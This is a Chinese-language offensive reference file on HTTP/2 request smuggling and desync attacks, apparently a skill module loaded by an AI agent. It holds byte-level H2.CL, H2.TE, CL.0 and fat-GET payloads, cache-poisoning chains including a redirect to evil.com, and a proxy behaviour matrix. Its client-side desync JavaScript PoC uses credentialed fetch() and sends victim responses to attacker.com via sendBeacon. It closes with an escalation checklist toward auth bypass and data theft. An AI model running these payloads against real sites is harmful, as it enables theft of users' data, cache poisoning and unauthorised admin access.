# HTTP/2 走私变体与高级去同步技术

> **AI 加载指令**：当你需要 H2.CL/H2.TE 字节级 payload、CL.0 去同步、Fat GET 走私、走私→缓存投毒链、客户端去同步（CSD）流程，或 CDN/反向代理行为矩阵时，加载本文件。假定主文件 [SKILL.md](./SKILL.md) 已加载，其中包含 CL.TE、TE.CL、TE.TE 基础知识。

---

## 1. H2.CL — HTTP/2 Content-Length 去同步

### 1.1 概念

前端与客户端使用 HTTP/2 通信，并在面向后端时降级为 HTTP/1.1。HTTP/2 帧有自己的长度字段（帧长度），但代理也可能向后端转发一个 `content-length` 头部。如果这两者不一致，后端信任 `content-length`，而前端信任 H2 帧边界。

### 1.2 攻击流程

```
Client ──[HTTP/2]──> Front-end proxy ──[HTTP/1.1]──> Back-end

1. Client sends H2 POST with:
   - H2 DATA frame containing: "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n"
   - content-length header: 0

2. Front-end (H2): reads entire DATA frame as body of first request
   → forwards to back-end as HTTP/1.1 POST

3. Back-end (H1): sees content-length: 0
   → treats body as empty
   → remaining bytes become: "GET /admin HTTP/1.1\r\nHost: target\r\n\r\n"
   → parsed as second request
```

### 1.3 字节级 payload

```http
:method: POST
:path: /
:authority: target.example
content-type: application/x-www-form-urlencoded
content-length: 0

GET /admin HTTP/1.1
Host: target.example

```

H2 DATA 帧携带整个主体，包括走私的 `GET /admin` 请求。`content-length: 0` 头部告诉后端该 POST 主体为空。

### 1.4 确认 H2.CL

```
Step 1: Send H2 POST with content-length: 0 and smuggled prefix "G"
Step 2: Follow immediately with normal GET / on same connection
Step 3: If back-end sees "GGET / HTTP/1.1" → 405 or error → confirmed

Timing version:
- Smuggle "GET /sleep?delay=10 HTTP/1.1..." 
- Subsequent request on same connection delayed → confirmed
```

---

## 2. H2.TE — HTTP/2 Transfer-Encoding 去同步

### 2.1 概念

HTTP/2 规范禁止在 H2 帧中使用 `transfer-encoding`。然而，一些前端代理在降级到 H1 时不会剥离它。如果后端在降级后的 H1 请求中看到 `transfer-encoding: chunked`，它会使用 chunked 解析，而前端使用的是 H2 帧边界。

### 2.2 攻击流程

```
Client ──[HTTP/2]──> Front-end proxy ──[HTTP/1.1]──> Back-end

1. Client sends H2 POST with:
   - transfer-encoding: chunked  (forbidden in H2, but proxy passes it through)
   - H2 DATA frame body: "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n"

2. Front-end: ignores transfer-encoding (H2 doesn't use it)
   → forwards entire DATA frame as H1 body

3. Back-end: sees transfer-encoding: chunked
   → parses "0\r\n\r\n" as end-of-chunks
   → remaining bytes = smuggled request
```

### 2.3 字节级 payload

```http
:method: POST
:path: /
:authority: target.example
content-type: application/x-www-form-urlencoded
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: target.example

```

### 2.4 变体

一些代理会规范化 `transfer-encoding` 头部。尝试混淆：

```http
transfer-encoding: chunked
Transfer-Encoding: chunked      (capitalized — H2 requires lowercase)
transfer-encoding: identity     (should be stripped but may pass)
transfer-encoding:  chunked     (extra space)
transfer-encoding: chunked\r\n  (trailing whitespace)
```

---

## 3. CL.0 — 连接关闭去同步

### 3.1 概念

当后端完全忽略 `content-length` 头部，并将主体长度读取为 0（无论 `content-length` 写的是什么）时，就发生 CL.0。剩余的主体字节留在套接字缓冲区中，供下一个请求使用。

与 CL.TE 或 TE.CL 不同，CL.0 不要求 `transfer-encoding`。它利用的是根本不消费主体的端点。

### 3.2 易受攻击条件

- 在读取完整主体之前就返回响应的端点（例如重定向、301/302）
- 忽略 POST 主体的静态文件服务器
- 健康检查端点
- 带有 `Connection: close` 却仍然复用套接字的端点

### 3.3 攻击流程

```
1. Send POST to endpoint that ignores body:
   POST /redirect-page HTTP/1.1
   Host: target.example
   Content-Length: 30

   GET /admin HTTP/1.1
   X: x

2. Back-end sends 301 redirect immediately without consuming body
3. The "GET /admin HTTP/1.1\r\nX: x" remains in socket buffer
4. Next request on this connection is prepended with smuggled bytes
```

### 3.4 检测

```bash
# Step 1: Find endpoints that respond without consuming body
# Candidates: redirects, 204, static pages serving POST

# Step 2: Send POST with Content-Length larger than actual body
curl -X POST https://target.com/static-page \
  -H "Content-Length: 50" \
  -d "GET /canary HTTP/1.1\r\nHost: target.com\r\n\r\n" \
  --http1.1

# Step 3: Send follow-up request on same connection
# If response matches /canary instead of expected page → CL.0 confirmed
```

### 3.5 与 CL.TE 的关键差异

| 方面 | CL.TE | CL.0 |
|---|---|---|
| 需要 TE 头部 | 是 | 否 |
| 前端/后端分歧 | CL 与 TE | CL 与"忽略主体" |
| 无需 chunked 支持即可工作 | 否 | 是 |
| 常见目标 | 解析 TE 的代理 | 静态服务器、重定向端点 |

---

## 4. FAT GET 请求走私

### 4.1 概念

一些反向代理允许带主体的 GET 请求（RFC 7230 允许但不鼓励）。前端可能转发该主体，但后端可能对 GET 请求忽略它，从而将主体字节留在缓冲区中。

### 4.2 payload

```http
GET / HTTP/1.1
Host: target.example
Content-Length: 55

GET /admin HTTP/1.1
Host: target.example
Cookie: admin=true

```

### 4.3 行为矩阵

| 代理/服务器 | GET 主体行为 |
|---|---|
| Nginx（作为代理） | 将主体转发到后端 |
| Apache（作为代理） | 通常转发主体 |
| HAProxy | 默认转发主体 |
| AWS ALB | 在 GET 上可能剥离主体 |
| Cloudflare | 在 GET 上可能剥离主体 |
| Express.js（后端） | 默认忽略 GET 主体 |
| Gunicorn（后端） | 忽略 GET 主体 |
| PHP-FPM | 忽略 GET 主体 |

当转发主体且后端忽略它时 → 去同步。

### 4.4 结合缓存

```http
GET /static/app.js HTTP/1.1
Host: target.example
Content-Length: 70

GET /admin/delete-user?id=1 HTTP/1.1
Host: target.example
Cookie: admin=true

```

如果代理缓存 `/static/app.js` 的响应，走私请求的响应可能被缓存在 `/static/app.js` 之下。

---

## 5. 请求走私 → 缓存投毒链

### 5.1 攻击链

```
1. Attacker smuggles a request that returns malicious content
2. The smuggled response is associated with a cacheable URL by the front-end
3. Cache stores malicious response under legitimate URL
4. All subsequent users requesting that URL get poisoned content
```

### 5.2 CL.TE → 缓存投毒示例

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 130
Transfer-Encoding: chunked

0

GET /static/app.js HTTP/1.1
Host: target.example
Content-Length: 10

x=1
```

**发生了什么**：
1. 前端（CL）：将所有内容作为一个 POST 请求发送
2. 后端（TE）：看到 POST 在 `0\r\n\r\n` 处结束，随后 `GET /static/app.js` 作为新请求
3. 后端响应走私的 `GET /static/app.js`——但其响应会与同一连接上的**下一个合法请求**匹配
4. 如果下一个合法请求是请求 `/static/app.js` → 缓存存储该匹配到的响应 → 被投毒

### 5.3 定向投毒

要控制**缓存什么**，走私一个返回攻击者可控内容的请求：

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 200
Transfer-Encoding: chunked

0

GET /redirect?url=https://evil.com/malicious.js HTTP/1.1
Host: target.example
X-Ignore: x
```

如果 `/redirect` 返回指向 `evil.com` 的 302 或 301，且缓存将其存储到下一个请求的 URL 下，那么该 URL 现在会对所有用户重定向到 `evil.com`。

### 5.4 通过响应队列错位进行缓存投毒

```
Connection:
  Request A (smuggled) → Response A
  Request B (victim's) → Response B

Cache expects:
  Request B's URL → Response B

Actual:
  Request B's URL → Response A (wrong response)
  
If Response A contains XSS or redirect → cached under Request B's URL
```

---

## 6. 客户端去同步（CSD）

### 6.1 概念

客户端去同步利用浏览器 `fetch()` API 的行为，在浏览器与 Web 服务器之间造成去同步。与服务端走私（会污染共享连接池）不同，CSD 污染的是**浏览器自身**到目标的连接。

### 6.2 前提条件

1. 目标服务器复用连接（并非每个响应都带 `Connection: close`）
2. 目标上（或同站）存在攻击者可注入 JavaScript 的页面
3. 服务器存在不消费完整请求主体的端点（CL.0 风格）

### 6.3 详细流程

```
1. Attacker's JS on victim's browser sends fetch() to target:

   fetch('https://target.com/trigger', {
     method: 'POST',
     mode: 'no-cors',
     credentials: 'include',
     body: 'GET /victim-data HTTP/1.1\r\nHost: target.com\r\n\r\n'
   });

2. Browser sends POST to /trigger with body containing smuggled GET
3. Server responds to POST immediately (ignoring body — CL.0)
4. Smuggled "GET /victim-data" remains in the TCP buffer

5. Attacker's JS sends a follow-up request on same connection:

   fetch('https://target.com/api/me', {
     credentials: 'include'
   });

6. Server processes the leftover "GET /victim-data" instead of "GET /api/me"
7. Response mismatch — browser gets /victim-data response for /api/me request
```

### 6.4 JavaScript PoC 模板

```javascript
async function desync(targetUrl, triggerPath, smuggledRequest) {
    const body = smuggledRequest;

    // Step 1: Trigger the desync (CL.0 on trigger endpoint)
    await fetch(targetUrl + triggerPath, {
        method: 'POST',
        mode: 'no-cors',
        credentials: 'include',
        body: body
    });

    // Step 2: Follow-up request on (hopefully) same connection
    const response = await fetch(targetUrl + '/api/profile', {
        credentials: 'include'
    });

    // Step 3: Exfiltrate if response is mismatched
    const data = await response.text();
    navigator.sendBeacon('https://attacker.com/log', data);
}

desync(
    'https://target.com',
    '/static/logo.png',  // CL.0-susceptible endpoint
    'GET /admin/users HTTP/1.1\r\nHost: target.com\r\n\r\n'
);
```

### 6.5 CSD 局限性

- 浏览器可能为后续请求使用不同连接 → 去同步失败
- 服务器端的 `Connection: close` 会阻止复用
- 到单一源的 HTTP/2 可能使用单连接（这实际上有利于 CSD）
- 同站 cookie 策略可能限制凭据的包含
- 难以可靠预测连接复用

### 6.6 通过基于暂停的去同步实现 CSD

```
1. Server has a timeout: if request body isn't fully received within N seconds, 
   server sends response and moves on
2. Attacker sends fetch() with:
   - Content-Length: 1000 (large)
   - Actual body: only 50 bytes + smuggled request
3. Server waits, times out, responds to partial request
4. Remaining bytes (smuggled request) stay in buffer
5. Next request on connection processes smuggled bytes
```

---

## 7. CDN / 反向代理行为矩阵

### 7.1 CL + TE 处理

| 产品 | 同时含 CL+TE | 优先 | 备注 |
|---|---|---|---|
| **HAProxy** | 两者均转发 | TE | 存在 TE 时剥离 CL（可配置） |
| **Nginx** | 拒绝双头部（400） | 不适用 | 严格 — 难以走私通过 |
| **Apache（mod_proxy）** | 两者均转发 | CL | 历史上的 CL.TE 来源 |
| **Cloudflare** | 规范化 | TE | 存在 TE 时剥离 CL；规范化很强 |
| **AWS ALB** | 规范化 | 视情况 | 历史上曾有 CL.TE 漏洞（已修补） |
| **AWS CloudFront** | 规范化 | CL | 可能放行 TE 混淆变体 |
| **Varnish** | 两者均转发 | TE | 可配置；默认优先 TE |
| **Traefik** | 两者均转发 | TE | 基于 Go `net/http`；严格的 chunked 解析 |
| **Envoy** | 拒绝双头部（400） | 不适用 | 非常严格的 HTTP/1.1 解析 |
| **Caddy** | 基于 Go；严格 | TE | 严格程度与 Envoy 类似 |
| **Squid** | 两者均转发 | CL | 历史上的 TE.CL 来源 |
| **IIS（ARR）** | 两者均转发 | CL | 历史上的 CL.TE/TE.CL 来源 |

### 7.2 HTTP/2 降级行为

| 产品 | H2→H1 降级 | TE 头部处理 | CL 透传 |
|---|---|---|---|
| **HAProxy** | 转换 | 可能传递 TE | 传递 CL |
| **Nginx** | 转换 | 剥离 TE（通常） | 传递 CL |
| **Cloudflare** | 转换 | 剥离 TE | 规范化 CL |
| **AWS ALB** | 转换 | 剥离 TE | 传递 CL |
| **AWS CloudFront** | 转换 | 可能传递混淆的 TE | 传递 CL |
| **Envoy** | 转换 | 剥离 TE | 严格校验 |
| **Traefik** | 转换 | 可能传递 TE | 传递 CL |

### 7.3 GET 主体处理

| 产品 | 转发 GET 主体 | 备注 |
|---|---|---|
| HAProxy | 是 | 默认行为 |
| Nginx | 是（作为代理） | 若存在主体则转发 |
| Apache | 是 | 转发主体 |
| Cloudflare | 剥离 | 移除 GET 主体 |
| AWS ALB | 取决于版本 | 可能剥离 |
| Varnish | 剥离 | 移除 GET 主体 |
| Envoy | 是 | 转发 |

### 7.4 连接复用行为

| 产品 | 后端连接池 | 对走私的影响 |
|---|---|---|
| HAProxy | 是（连接池） | 高风险 — 走私数据影响其他用户 |
| Nginx | 是（上游 keepalive） | 高风险 |
| Cloudflare | 是 | 高风险但规范化很强 |
| AWS ALB | 是 | 高风险 |
| Envoy | 是 | 较低风险（严格解析） |
| Varnish | 可配置 | 取决于 `beresp.do_stream` |

---

## 8. 测试方法论

### 8.1 安全探测顺序

```
1. Identify architecture:
   - Check Via, Server, X-Served-By headers
   - Detect CDN (Cloudflare cf-ray, CloudFront x-amz-cf-id, etc.)

2. HTTP version probing:
   - curl --http2 https://target.com -v
   - Check if ALPN negotiation includes h2

3. Time-based desync detection:
   a. CL.TE probe:
      POST / HTTP/1.1
      Content-Length: 4
      Transfer-Encoding: chunked

      1
      A
      0

   b. If response is delayed → back-end is waiting for chunked end → CL.TE likely

4. H2 desync:
   - Send H2 request with content-length: 0 + body containing smuggled prefix
   - Follow with normal request; observe if response matches smuggled path

5. CL.0 detection:
   - Find endpoints returning without consuming body (redirects, static files)
   - Send POST with excess body, follow with normal GET
```

### 8.2 工具

| 工具 | 用途 |
|---|---|
| **Burp Suite HTTP Request Smuggler** | 自动化变体扫描 |
| **h2csmuggler**（GitHub） | HTTP/2 明文走私 |
| **smuggler.py**（defparam） | CL.TE、TE.CL、TE.TE 自动化 |
| **http2smugl**（GitHub） | H2 专用去同步测试 |
| **curl** 配合 `--http2` / `--http1.1` | 手动 H2/H1 探测 |
| **hyper**（Python） | 底层 H2 帧构造 |

### 8.3 影响升级清单

```
□ Confirmed desync variant (CL.TE / TE.CL / H2.CL / H2.TE / CL.0)
□ Can smuggle full request? (not just prefix)
□ Connection pooling enabled? (affects other users → critical)
□ Cacheable endpoints exist? (→ cache poisoning)
□ Authenticated endpoints reachable? (→ auth bypass, data theft)
□ Can reflect content in response? (→ stored XSS via cache)
□ Admin/internal paths accessible? (→ privilege escalation)
□ Client-side desync possible? (→ per-user attacks)
```
